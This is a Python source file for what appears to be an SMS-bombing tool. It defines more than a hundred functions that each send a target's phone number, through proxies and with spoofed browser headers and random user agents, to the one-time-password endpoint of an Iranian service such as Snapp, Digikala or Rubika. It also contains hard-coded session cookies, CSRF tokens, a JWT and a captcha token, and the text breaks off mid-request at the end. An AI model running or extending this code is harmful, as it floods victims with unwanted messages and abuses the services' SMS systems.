import requests

_original_post = requests.post
_original_get = requests.get

def _patched_post(*args, **kwargs):
    kwargs.setdefault('timeout', 15)
    return _original_post(*args, **kwargs)

def _patched_get(*args, **kwargs):
    kwargs.setdefault('timeout', 15)
    return _original_get(*args, **kwargs)

requests.post = _patched_post
requests.get  = _patched_get

# -------------------------------------------------------------------
# 2. Now import the aliases – they will point to the patched versions
# -------------------------------------------------------------------
from requests import post, get
from user_agent import generate_user_agent
from Plugins.my_handler import *

handler = Handler()

@handler.sms_api
def snapp(num, proxies):
        post(proxies=proxies, url="https://app.snapp.taxi/api/api-passenger-oauth/v2/otp",
            json={"cellphone": "+98"+num}, headers={"Host": "app.snapp.taxi", "content-length": "29", "x-app-name": "passenger-pwa", "x-app-version": "5.0.0", "app-version": "pwa", "user-agent": "Mozilla/5.0 (Linux; Android 9; SM-G950F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/84.0.4147.111 Mobile Safari/537.36", "content-type": "application/json", "accept": "*/*", "origin": "https://app.snapp.taxi", "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://app.snapp.taxi/login/?redirect_to\u003d%2F", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6", "cookie": "_gat\u003d1"},)

@handler.sms_api
def tapsi(num, proxies):
    post(proxies=proxies, url="https://tap33.me/api/v2/user", 
                json={"credential":{"phoneNumber":f'0{num}',"role":"PASSENGER"}},)


@handler.sms_api
def torob(num, proxies):
    get(proxies=proxies, url=f'https://api.torob.com/a/phone/send-pin/?phone_number=0{num}',
                headers={"Host": "api.torob.com","user-agent": "Mozilla/5.0 (Linux; Android 9; SM-G950F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/84.0.4147.111 Mobile Safari/537.36","accept": "*/*","origin": "https://torob.com","sec-fetch-site": "same-site","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": "https://torob.com/user/","accept-encoding": "gzip, deflate, br","accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6","cookie": "amplitude_id_95d1eb61107c6d4a0a5c555e4ee4bfbbtorob.com\u003deyJkZXZpY2VJZCI6ImFiOGNiOTUyLTk1MTgtNDhhNS1iNmRjLTkwZjgxZTFjYmM3ZVIiLCJ1c2VySWQiOm51bGwsIm9wdE91dCI6ZmFsc2UsInNlc3Npb25JZCI6MTU5Njg2OTI4ODM1MSwibGFzdEV2ZW50VGltZSI6MTU5Njg2OTI4ODM3NCwiZXZlbnRJZCI6MSwiaWRlbnRpZnlJZCI6Miwic2VxdWVuY2VOdW1iZXIiOjN9"},)

@handler.sms_api
def alibaba(num, proxies):
    post(proxies=proxies, url="https://ws.alibaba.ir/api/v3/account/mobile/otp",
                json={"phoneNumber":f'0{num}'},
                )
    

@handler.sms_api
def snapmarket(num, proxies):
    post(proxies=proxies, url="https://account.api.balad.ir/api/web/auth/login/",
                json={
                    "phone_number": f'0{num}',
                    "os_type": "W"
                },
    )


@handler.sms_api
def miareh(num, proxies): get(proxies=proxies, url=f'https://www.miare.ir/p/restaurant/#/login?phone=0{num}',)


@handler.sms_api
def ostadkar(num, proxies): post(proxies=proxies, url="https://api.ostadkr.com/login",json={"mobile": f'0{num}'},)


@handler.sms_api
def drnext(num, proxies):
            post(proxies=proxies, url="https://cyclops.drnext.ir/v1/patients/auth/send-verification-token", 
                json={
                    "source": "besina",
                    "mobile": f'0{num}'
                }, )


@handler.sms_api
def behtarino(num, proxies):        
    post(proxies=proxies, url="https://bck.behtarino.com/api/v1/users/jwt_phone_verification/", 
                json={"phone": f'0{num}'},
            )

@handler.sms_api
def behtarino(num, proxies):
            post(proxies=proxies, url="https://bck.behtarino.com/api/v1/users/jwt_phone_verification/", 
                json={"phone": f'0{num}'})

@handler.sms_api
def bit24(num, proxies):
    post(proxies=proxies, url='https://bit24.cash/auth/bit24/api/v3/auth/check-mobile',
                json={"mobile": f'0{num}',
                    "contry_code": "98"})             

@handler.sms_api
def drdr(num, proxies):
        post(proxies=proxies, url="https://drdr.ir/api/v3/auth/login/mobile/init",
                    json={"mobile": num})

@handler.sms_api
def drto(num, proxies):
    get("https://api.doctoreto.com/api/web/patient/v1/accounts/register",
                    json={
                        "mobile": num,
                        "captcha": "",
                        "country_id": 205
                    })

@handler.sms_api
def okala(num, proxies):
    post(proxies=proxies, url="https://api-react.okala.com/C/CustomerAccount/OTPRegister",
                    json={"mobile": f'0{num}',
                            "deviceTypeCode": 0, "confirmTerms": True, "notRobot": False},)    


@handler.sms_api
def banimod(num, proxies):
    post(proxies=proxies, url="https://mobapi.banimode.com/api/v2/auth/request",
                    json={"phone": f'0{num}' })

@handler.sms_api
def beroozmarket(num, proxies):
    post(proxies=proxies, url="https://api.beroozmart.com/api/pub/account/send-otp",
                    json={"mobile": f'0{num}', "sendViaSms": True, "email": "null", "sendViaEmail": False},)

@handler.sms_api
def itoll(num, proxies):
    post(proxies=proxies, url="https://app.itoll.com/api/v1/auth/login",
                    json={"mobile": f'0{num}'})

@handler.sms_api
def gap(num, proxies):
    get(proxies=proxies, url=f'https://core.gap.im/v1/user/add.json?mobile=%2B98{num}')

@handler.sms_api
def pinket(num, proxies):
    post(proxies=proxies, url="https://pinket.com/api/cu/v2/phone-verification",
                    json={"phoneNumber": f'0{num}'})
    

@handler.sms_api
def football360(num, proxies):
    post(proxies=proxies, url="https://football360.ir/api/auth/verify-phone/",
                    json={"phone_number": "+98"+num})

@handler.sms_api
def pinorest(num, proxies):
    post(proxies=proxies, url="https://api.pinorest.com/frontend/auth/login/mobile",
                    json={"mobile": f'{num}'})


@handler.sms_api
def mrbilit(num, proxies): get(proxies=proxies, url=f'https://auth.mrbilit.com/api/login/exists/v2?mobileOrEmail=0{num}&source=2&sendTokenIfNot=true')

@handler.sms_api
def hamrahmechanich(num, proxies):
    post(proxies=proxies, url="https://www.hamrah-mechanic.com/api/v1/membership/otp",
            json={"PhoneNumber":f'0{num}',"prevDomainUrl":"https://www.google.com/","landingPageUrl":"https://www.hamrah-mechanic.com/cars-for-sale/","orderPageUrl":"https://www.hamrah-mechanic.com/membersignin/","prevUrl":"https://www.hamrah-mechanic.com/cars-for-sale/","referrer":"https://www.google.com/"},)


@handler.sms_api
def lendo(num, proxies):
    post(proxies=proxies, url="https://api.lendo.ir/api/customer/auth/send-otp",
                    json={ "mobile": f'0{num}'},
            )

@handler.sms_api
def taghche(num, proxies):
    post(proxies=proxies, url="https://gw.taaghche.com/v4/site/auth/login",
                    json={"contact": f'0{num}', "forceOtp": False},
    )

@handler.sms_api
def fidibo(num, proxies):
    post("https://fidibo.com/user/login-by-sms", 
                    f'mobile_number={num}&country_code=ir&K1YwQTI0V2xtb3lZNGw0TDhDZm1SUT09=c0tjS0ViOTE2b5F1eE9MRjdLWEhodz09',
            )
    
@handler.sms_api
def khodro45(num, proxies):
    post(proxies=proxies, url="https://khodro45.com/api/v1/customers/otp/", 
                    json={"mobile": f'0{num}'},
                )

@handler.sms_api
def pateh(num, proxies):
    post(proxies=proxies, url="https://api.pateh.com/api/v1/LoginOrRegister",
                        json={"mobile": f'0{num}'}
                        ,
                        headers={
    "authority": "api.pateh.com",
    "method": "POST",
    "path": "/api/v1/LoginOrRegister",
    "scheme": "https",
    "Accept": "application/json, text/plain, */*",
    "Accept-Encoding": "gzip, deflate, br",
    "Accept-Language": "en-US,en;q=0.9,fa;q=0.8",
    "Content-Length": "24",
    "Content-Type": "application/json;charset=UTF-8",
    "Origin": "https://www.pateh.com",
    "Referer": "https://www.pateh.com/",
    "Sec-Ch-Ua": '"Google Chrome";v="117", "Not;A=Brand";v="8", "Chromium";v="117"',
    "Sec-Ch-Ua-Mobile": "?0",
    "Sec-Ch-Ua-Platform": "Windows",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-site",
    "User-Agent": generate_user_agent(os="win")
            })    

@handler.sms_api
def ketabchi(num, proxies):
    post(proxies=proxies, url="https://ketabchi.com/api/v1/auth/requestVerificationCode",
                    json={"auth": {"phoneNumber": f'0{num}'}},
                    )

@handler.sms_api
def reyanertebet(num, proxies):
    post(proxies=proxies, url="https://pay.rayanertebat.ir/api/User/Otp?t=1692088339811",
                    json={"mobileNo": f'0{num}'},
                    )

@handler.sms_api
def bimito(num, proxies):
    post(proxies=proxies, url="https://bimito.com/api/vehicleorder/v2/app/auth/login-with-verify-code",
                    json={"phoneNumber": f'0{num}', "isResend": False},
                    )

@handler.sms_api
def pindo(num, proxies):
    post(proxies=proxies, url="https://api.pindo.ir/v1/user/login-register/",
                    json={"phone": f'0{num}'},
                    )

@handler.sms_api
def delino(num, proxies):
    post(proxies=proxies, url="https://www.delino.com/user/register",
                    json={ "mobile": f'0{num}'},
                    )

@handler.sms_api
def zoodex(num, proxies):
    post(proxies=proxies, url="https://admin.zoodex.ir/api/v1/login/check",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def kukala(num, proxies):
    post(proxies=proxies, url="https://api.kukala.ir/api/user/Otp", 
                    json={"phoneNumber": f'0{num}'},
                    )

@handler.sms_api
def baskol(num, proxies):
    post(proxies=proxies, url="https://www.buskool.com/send_verification_code",
                    json={"phone": f'0{num}'},
                    )

@handler.sms_api
def threetex(num, proxies):
    post(proxies=proxies, url="https://3tex.io/api/1/users/validation/mobile",
                    json={"receptorPhone": f'0{num}'},
                    )

@handler.sms_api
def deniizshop(num, proxies):
    post(proxies=proxies, url="https://deniizshop.com/api/v1/sessions/login_request",
                    json={"mobile_number": f'0{num}'},
                    )

@handler.sms_api
def flightio(num, proxies):
    post(proxies=proxies, url="https://flightio.com/bff/Authentication/CheckUserKey",
                    json={"userKey": f'0{num}'},
                    )

@handler.sms_api
def abantether(num, proxies):
    post(proxies=proxies, url="https://abantether.com/users/register/phone/send/",
                    json={"phoneNumber": f'0{num}'},
                    )

@handler.sms_api
def pooleno(num, proxies):
    post(proxies=proxies, url="https://api.pooleno.ir/v1/auth/check-mobile",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def wideapp(num, proxies):
    post(proxies=proxies, url="https://agent.wide-app.ir/auth/token",
                    json={"grant_type": "otp", "client_id": "62b30c4af53e3b0cf100a4a0", "phone": f'0{num}'},
            )

@handler.sms_api
def iranlms(num, proxies):
    post(proxies=proxies, url="https://messengerg2c4.iranlms.ir/",
                    json={"se": f'0{num}'},
                    )

@handler.sms_api
def classino(num, proxies):
    post(proxies=proxies, url="https://nx.classino.com/otp/v1/api/login",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def snappfood(num, proxies):
    post(proxies=proxies, url="https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass?lat=35.774&long=51.418&sms_apialClient=WEBSITE&client=WEBSITE&deviceType=WEBSITE&appVersion=8.1.0&UDID=39c62f64-3d2d-4954-9033-816098559ae4&locale=fa",
                    json={"cellphone": f'0{num}'},
                    )

@handler.sms_api
def bitbarg(num, proxies):
    post(proxies=proxies, url="https://api.bitbarg.com/api/v1/authentication/registerOrLogin",
                    json={"phone": f'0{num}'},
                    )

@handler.sms_api
def bahramshop(num, proxies):
    post(proxies=proxies, url="https://api.bahramshop.ir/api/user/validate/username",
                    json={"username": f'0{num}'},
                    )

@handler.sms_api
def tak(num, proxies):
    post(proxies=proxies, url="https://takshopaccessorise.ir/api/v1/sessions/login_request",
                    json={"mobile_phone": f'0{num}'},
                    )

@handler.sms_api
def chamedon(num, proxies):
    post(proxies=proxies, url="https://chamedoon.com/api/v1/membership/guest/request_mobile_verification",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def kilid(num, proxies):
    post(proxies=proxies, url="https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def otaghak(num, proxies):
    post(proxies=proxies, url="https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode",
                    json={"userName": f'0{num}'},
                    )

@handler.sms_api
def shab(num, proxies):
    post(proxies=proxies, url="https://www.shab.ir/api/fa/sandbox/v_1_4/auth/enter-mobile",
                    json={"mobile": f'0{num}'},
                    )
    
@handler.sms_api
def raybit(num, proxies):
    post(proxies=proxies, url="https://api.raybit.net:3111/api/v1/authentication/register/mobile",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def farvi(num, proxies):
    post(proxies=proxies, url="https://farvi.shop/api/v1/sessions/login_request",
                    json={"mobile_phone": f'0{num}'},
                    )    

@handler.sms_api
def namava(num, proxies):
    post(proxies=proxies, url="https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request",
                    json={"UserName": f'0{num}'},
                    )

@handler.sms_api
def a4baz(num, proxies):
    post(proxies=proxies, url="https://a4baz.com/api/web/login",
                    json={"cellphone": f'0{num}'},
                    )

@handler.sms_api
def anargift(num, proxies):
    post(proxies=proxies, url="https://api.anargift.com/api/people/auth",
                    json={"user": f'0{num}'},
                    )


@handler.sms_api
def nobat(num, proxies):
    post(proxies=proxies, url="https://nobat.ir/api/public/patient/login/phone",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def ayantech(num, proxies):
    post(proxies=proxies, url="https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode",
                    json={"Parametrs": {"ApplicationType": "Web","ApplicationUniqueToken": None, "ApplicationVersion": "1.0.0","MobileNumber": f'0{num}' }},
                    )

@handler.sms_api
def simkhan(num, proxies):
    post(proxies=proxies, url="https://www.simkhanapi.ir/api/users/registerV2",
                    json={"mobileNumber": f'0{num}'},
                    )

@handler.sms_api
def sibirani(num, proxies):
    post(proxies=proxies, url="https://sandbox.sibirani.ir/api/v1/user/invite",
                    json={"username": f'0{num}'},
                    )

@handler.sms_api
def hyperjan(num, proxies):
    post(proxies=proxies, url="https://shop.hyperjan.ir/api/users/manage",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def digikala(num, proxies):
    post(proxies=proxies, url="https://api.digikala.com/v1/user/authenticate/",
            json={"username": f'0{num}'},
                    )

@handler.sms_api
def hiword(num, proxies):
    post(proxies=proxies, url="https://hiword.ir/wp-json/otp-login/v1/login",
                    json={"identifier": f'0{num}'},
                    )

@handler.sms_api
def tikban(num, proxies):
    post(proxies=proxies, url="https://tikban.com/Account/LoginAndRegister",
                    json={"cellPhone": f'0{num}'},
                    )


@handler.sms_api
def dicardo(num, proxies):
    post(proxies=proxies, url="https://dicardo.com/main/sendsms",
                    json={"phone": f'0{num}'},
                    )

@handler.sms_api
def digistyle(num, proxies):
    post(proxies=proxies, url="https://www.digistyle.com/users/login-register/",
                    json={"loginRegister[email_phone]": f'0{num}'},
                    )

@handler.sms_api
def banankala(num, proxies):
    post(proxies=proxies, url="https://banankala.com/home/login",
                    json={"Mobile": f'0{num}'},
                    )

@handler.sms_api
def offdecor(num, proxies):
    post(proxies=proxies, url="https://www.offdecor.com/index.php?route=account/login/sendCode",
                    json={"phone": f'0{num}'},
                    )

@handler.sms_api
def exo(num, proxies):
    post(proxies=proxies, url="https://exo.ir/index.php?route=account/mobile_login",
                    json={"mobile_number": f'0{num}'},
                    )

@handler.sms_api
def shahrefarsh(num, proxies):
    post(proxies=proxies, url="https://shahrfarsh.com/Account/Login",
                    json={"phoneNumber": f'0{num}'},
                    )

@handler.sms_api
def beheshticarpet(num, proxies):
    post(proxies=proxies, url="https://takfarsh.com/wp-content/themes/bakala/template-parts/send.php",
                    json={"phone_email": f'0{num}'},
                    )

@handler.sms_api
def khanomi(num, proxies):
    post(proxies=proxies, url="https://www.khanoumi.com/accounts/sendotp",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def rojashop(num, proxies):
    post(proxies=proxies, url="https://rojashop.com/api/auth/sendOtp",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def dadpardaz(num, proxies):
    post(proxies=proxies, url="https://dadpardaz.com/advice/getLoginConfirmationCode",
                    json={"mobile": f'0{num}'},
                    )


@handler.sms_api
def rokla(num, proxies):
    post(proxies=proxies, url="https://api.rokla.ir/api/request/otp",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def khodro45(num, proxies):
    post(proxies=proxies, url="https://khodro45.com/api/v1/customers/otp/",
                    json={"mobile": f'0{num}'},
                    )

@handler.sms_api
def pezeshket(num, proxies):
    post(proxies=proxies, url="https://api.pezeshket.com/core/v1/auth/requestCode",
                    json={"mobileNumber": f'0{num}'},
                    )

@handler.sms_api
def virgool(num, proxies):
    post(proxies=proxies, url="https://virgool.io/api/v1.4/auth/verify",
                    json={"method": "phone", "identifier": f'0{num}'},
                    )

@handler.sms_api
def timcheh(num, proxies):
    post(proxies=proxies, url="https://api.timcheh.com/auth/otp/send",
                    json={"mobile": f'0{num}'},
                    )


@handler.sms_api
def paklean(num, proxies):
    post(proxies=proxies, url="https://client.api.paklean.com/user/resendCode",
                    json={"username": f'0{num}'},
                    )

@handler.sms_api
def daal(num, proxies):
    post(proxies=proxies, url="https://daal.co/api/authentication/login-register/method/phone-otp/user-role/customer/verify-request"
        ,headers={ "Accept": "application/json",
                },
                json={ "phone": f"0{num}"})

@handler.sms_api
def bimebazar(num, proxies):
    post(proxies=proxies, url="https://bimebazar.com/accounts/api/login_sec/",
                json={ "username": f"0{num}"},
                )

@handler.sms_api
def azki(num, proxies):
    post(proxies=proxies, url="https://www.azki.co/api/vehicleorder/v2/app/auth/check-login-availability/",
                json={"phoneNumber": f"0{num}"},
                )

@handler.sms_api
def safarmarket(num, proxies):
    post(proxies=proxies, url="https://safarmarket.com//api/security/v2/user/otp",
                json={"phone": f"0{num}"},
                )

@handler.sms_api
def shad(num, proxies):
    shadH = {"Host": "shadmessenger12.iranlms.ir", "content-length": "96", "accept": "application/json, text/plain, */*", "user-agent": generate_user_agent(os="android"), "content-type": "text/plain","origin": "https://shadweb.iranlms.ir", "sec-fetch-site": "same-site", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://shadweb.iranlms.ir/", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6"}
    shadD = {"api_version": "3", "method": "sendCode", "data": {"phone_number": "098"+num, "send_type": "SMS"}}
    post(proxies=proxies, url="https://shadmessenger12.iranlms.ir/", headers=shadH, json=shadD)

@handler.sms_api
def emtiaz(num, proxies):
    emH = {"Host": "web.emtiyaz.app", "Connection": "keep-alive", "Content-Length": "28", "Cache-Control": "max-age\u003d0", "Upgrade-Insecure-Requests": "1", "Origin": "https://web.emtiyaz.app", "Content-Type": "application/x-www-form-urlencoded", "User-Agent": generate_user_agent(os="android"), "Accept": "text/html,application/xhtml+xml,application/xml;q\u003d0.9,image/webp,image/apng,*/*;q\u003d0.8,application/signed-exchange;v\u003db3;q\u003d0.9", "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-User": "?1", "Sec-Fetch-Dest": "document", "Referer": "https://web.emtiyaz.app/login", "Accept-Encoding": "gzip, deflate, br", "Accept-Language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6", "Cookie": "__cfduid\u003dd3744e2448268f90a1ea5a4016884f7331596404726; __auc\u003dd86ede5a173b122fb752f98d012; _ga\u003dGA1.2.719537155.1596404727; __asc\u003d7857da15173c7c2e3123fd4c586; _gid\u003dGA1.2.941061447.1596784306; _gat_gtag_UA_124185794_1\u003d1"}
    emD = "send=1&cellphone=0"+num
    post(proxies=proxies, url="https://web.emtiyaz.app/json/login", headers=emH, data=emD)

@handler.sms_api
def azinja(num, proxies):
        n4 = "------WebKitFormBoundarycIO8Y5lNAbbiVXKS\r\nContent-Disposition: form-data; name=\"mobile\"\r\n\r\n0"+num+"\r\n------WebKitFormBoundarycIO8Y5lNAbbiVXKS--\r\n"
        rhead = {"Host": "arzinja.app","content-type": "multipart/form-data; boundary=----WebKitFormBoundarycIO8Y5lNAbbiVXKS","sec-ch-ua": "\"Chromium\";v=\"110\", \"Not A(Brand\";v=\"24\", \"Google Chrome\";v=\"110\"","accept": "application/json, text/plain, */*","sec-ch-ua-mobile": "?1","user-agent": generate_user_agent(os="android"),"sec-ch-ua-platform": "Android","origin": "https://arzinja.info","sec-fetch-site": "cross-site","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": "https://arzinja.info/","accept-encoding": "gzip, deflate, br","accept-language": "fa-IR,fa;q=0.9,en-US;q=0.8,en;q=0.7"}
        post(proxies=proxies, url="https://arzinja.app/api/login",data=n4, headers=rhead)


@handler.sms_api
def rubika(num, proxies):
    ruH = {"Host": "messengerg2c4.iranlms.ir", "content-length": "96", "accept": "application/json, text/plain, */*", "user-agent": generate_user_agent(os="android"), "content-type": "text/plain","origin": "https://web.rubika.ir", "sec-fetch-site": "cross-site", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://web.rubika.ir/", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6"}
    ruD = {"api_version": "3", "method": "sendCode", "data": {"phone_number": num, "send_type": "SMS"}}
    post(proxies=proxies, url="https://messengerg2c4.iranlms.ir/", headers=ruH, json=ruD)


@handler.sms_api
def bama(num, proxies):
    bamaH = {"Host": "bama.ir", "content-length": "22", "accept": "application/json, text/javascript, */*; q\u003d0.01", "x-requested-with": "XMLHttpRequest", "user-agent": generate_user_agent(os="android"), "csrf-token-bama-header": "CfDJ8N00ikLDmFVBoTe5ae5U4a2G6aNtBFk_sA0DBuQq8RmtGVSLQEq3CXeJmb0ervkK5xY2355oMxH2UDv5oU05FCu56FVkLdgE6RbDs1ojMo90XlbiGYT9XaIKz7YkZg-8vJSuc7f3PR3VKjvuu1fEIOE", "content-type": "application/x-www-form-urlencoded; charset\u003dUTF-8", "origin": "https://bama.ir", "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://bama.ir/Signin?ReturnUrl\u003d%2Fprofile", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6", "cookie": "CSRF-TOKEN-BAMA-COOKIE\u003dCfDJ8N00ikLDmFVBoTe5ae5U4a1o5aOrFp-FIHLs7P3VvLI7yo6xSdyY3sJ5GByfUKfTPuEgfioiGxRQo4G4JzBin1ky5-fvZ1uKkrb_IyaPXs1d0bloIEVe1VahdjTQNJpXQvFyt0tlZnSAZFs4eF3agKg"}
    bamaD = "cellNumber=0"+num
    post(proxies=proxies, url="https://bama.ir/signin-checkforcellnumber", headers=bamaH, data=bamaD)



@handler.sms_api
def digify(num, proxies):
    n4 = {"operationName":"Mutation","variables":{"content":{"phone_number":"0"+num}},"query":"mutation Mutation($content: MerchantRegisterOTPSendContent) {\n  merchantRegister {\n    otpSend(content: $content)\n    __typename\n  }\n}"}
    rhead = {"content-type": "application/json","accept": "*/*","sec-ch-ua": "\"Chromium\";v=\"110\", \"Not A(Brand\";v=\"24\", \"Google Chrome\";v=\"110\"","user-agent": generate_user_agent(os="android"),"sec-ch-ua-platform": "\"Android\"","origin": "https://register.digify.shop","sec-fetch-site": "same-site","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": "https://register.digify.shop/","accept-encoding": "gzip, deflate, br","accept-language": "fa-IR,fa;q=0.9,en-US;q=0.8,en;q=0.7","content-length": "233","host": "apollo.digify.shop"}
    post(proxies=proxies, url="https://apollo.digify.shop/graphql",json=n4, headers=rhead)


@handler.sms_api
def snappmarket(num, proxies):
    smarketU = f'https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone=0{num}'
    smarketH = {'referer': 'https://snapp.market/','user-agent': generate_user_agent(os="linux")}
    post(proxies=proxies, url=smarketU, headers=smarketH)

@handler.sms_api
def chartex(num, proxies):

    arkaH = {"Host": "api.chartex.net", "User-Agent": generate_user_agent(os="win"), "Accept": "application/json, text/plain, */*", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate, br", "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "Origin, Accept, Content-Type, Authorization, Access-Control-Allow-Origin", "provider-code": "RUBIKA", "Authorization": "JWT eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE1OTgwMzU0NDEsImlhdCI6MTU5Nzg2MjY0MSwibmJmIjoxNTk3ODYyNjQxLCJhZCI6MTA2NDIxLCJpZCI6MTA2NDIyLCJyb2xlIjoiR1VFU1QiLCJzZXNzaW9uX2tleSI6ImxvZ2luX3Nlc3Npb25fMTA2NDIxXzEwNjQyMl9JQXdqUkZrTVBMUWhJeG5oSGFlQXdqVHciLCJwYyI6bnVsbCwiYyI6IklSUiJ9.wMAa_fI7VVBal8IhBeM-6wmGK4bDUOEj2fjoKhknyRk", "Cache-Control": "no-cache", "Plugin-version": "3.12.15", "Content-Type": "application/json;charset=utf-8", "Content-Length": "69", "Origin": "https://arkasafar.ir", "Connection": "keep-alive", "Referer": "https://arkasafar.ir/"}
    arkaD = {"mobile": "0" + num, "country_code": "IR", "provider_code": "RUBIKA"}
    post(proxies=proxies, url='https://api.chartex.net/api/v2/user/validate', headers=arkaH, json=arkaD)

@handler.sms_api
def snapptrip(num, proxies):
    sTripH = {"Host": "www.snapptrip.com", "User-Agent": generate_user_agent(os="win"), "Accept": "*/*", "Accept-Language": "fa", "Accept-Encoding": "gzip, deflate, br", "Content-Type": "application/json; charset=utf-8", "lang": "fa", "X-Requested-With": "XMLHttpRequest", "Content-Length": "134", "Origin": "https://www.snapptrip.com", "Connection": "keep-alive", "Referer": "https://www.snapptrip.com/","Cookie": "route=1597937159.144.57.429702; unique-cookie=KViXnCmpkTwY7rY; appid=g*-**-*; ptpsession=g--196189383312301530; _ga=GA1.2.118271034.1597937174; _ga_G8HW6QM8FZ=GS1.1.1597937169.1.0.1597937169.60; _gid=GA1.2.561928072.1597937182; _gat_UA-107687430-1=1; analytics_campaign={%22source%22:%22google%22%2C%22medium%22:%22organic%22}; analytics_session_token=445b5d83-abeb-7ffd-091e-ea1ce5cfcb52; analytics_token=2809eef3-a3cf-7b9c-4191-8d8be8e5c6b7; yektanet_session_last_activity=8/20/2020; _hjid=b1148e0d-8d4b-4a3d-9934-0ac78569f4ea; _hjAbsoluteSessionInProgress=0; MEDIAAD_USER_ID=6648f107-1407-4c83-97a1-d39c9ec8ccad", "TE": "Trailers"}
    sTripD = {"lang": "fa", "country_id": "860", "password": "snaptrippass", "mobile_phone": "0" + num, "country_code": "+98", "email": "example@gmail.com"}
    post(proxies=proxies, url='https://www.snapptrip.com/register',  headers=sTripH, json=sTripD)


@handler.sms_api
def okcs(num, proxies):
    rhead = {"user-agent": generate_user_agent()}
    get(proxies=proxies, url="https://okcs.com/users/mobilelogin?mobile=0" + num, headers=rhead)


@handler.sms_api
def takshopaccessorise(num, proxies):
    n4 = {"mobile_phone": "0"+num}
    post(proxies=proxies, url="https://takshopaccessorise.ir/api/v1/sessions/login_request",json=n4)

@handler.sms_api
def bitpin(num, proxies):
    n4 = {"phone": "0"+num,"captcha_token": ""}
    rhead = {"content-type": "application/json","accept": "application/json, text/plain, */*","sec-ch-ua": "\"Chromium\";v=\"110\", \"Not A(Brand\";v=\"24\", \"Google Chrome\";v=\"110\"","user-agent": generate_user_agent(os="android"),"sec-ch-ua-platform": "\"Android\"","origin": "https://bitpin.ir","sec-fetch-site": "same-site","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": "https://bitpin.ir/","accept-encoding": "gzip, deflate, br","accept-language": "fa-IR,fa;q=0.9,en-US;q=0.8,en;q=0.7","content-length": "42","host": "api.bitpin.ir"}
    post(proxies=proxies, url="https://api.bitpin.ir/v1/usr/sub_phone/",json=n4, headers=rhead)

@handler.sms_api
def publisha(num, proxies):
    rhead = {"user-agent": generate_user_agent()}
    pubisha_request = "mobile=0"+num
    pubisha_url = 'https://www.pubisha.com/login/checkCustomerActivation'
    post(pubisha_url, json=pubisha_request, headers=rhead)

@handler.sms_api
def wisgoon(num, proxies):

    post("https://gateway.wisgoon.com/api/v1/auth/login/",json={"phone": "0"+num, "recaptcha-response": "03AGdBq25IQtuwqOIeqhl7Tx1EfCGRcNLW8DHYgdHSSyYb0NUwSj5bwnnew9PCegVj2EurNyfAHYRbXqbd4lZo0VJTaZB3ixnGq5aS0BB0YngsP0LXpW5TzhjAvOW6Jo72Is0K10Al_Jaz7Gbyk2adJEvWYUNySxKYvIuAJluTz4TeUKFvgxKH9btomBY9ezk6mxnhBRQeMZYasitt3UCn1U1Xhy4DPZ0gj8kvY5B0MblNpyyjKGUuk_WRiS_6DQsVd5fKaLMy76U5wBQsZDUeOVDD9CauPUR4W_cNJEQP1aPloEHwiLJtFZTf-PVjQU-H4fZWPvZbjA2txXlo5WmYL4GzTYRyI4dkitn3JmWiLwSdnJQsVP0nP3wKN0LV3D7DjC5kDwM0EthEz6iqYzEEVD-s2eeWKiqBRfTqagbMZQfW50Gdb6bsvDmD2zKV8nf6INvfPxnMZC95rOJdHOY-30XGS2saIzjyvg","token": "e622c330c77a17c8426e638d7a85da6c2ec9f455"}, headers={"Host": "gateway.wisgoon.com","content-length": "582","accept": "application/json","save-data": "on","user-agent": generate_user_agent(os="android"),"content-type": "application/json","origin": "https://m.wisgoon.com","sec-fetch-site": "same-site","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": 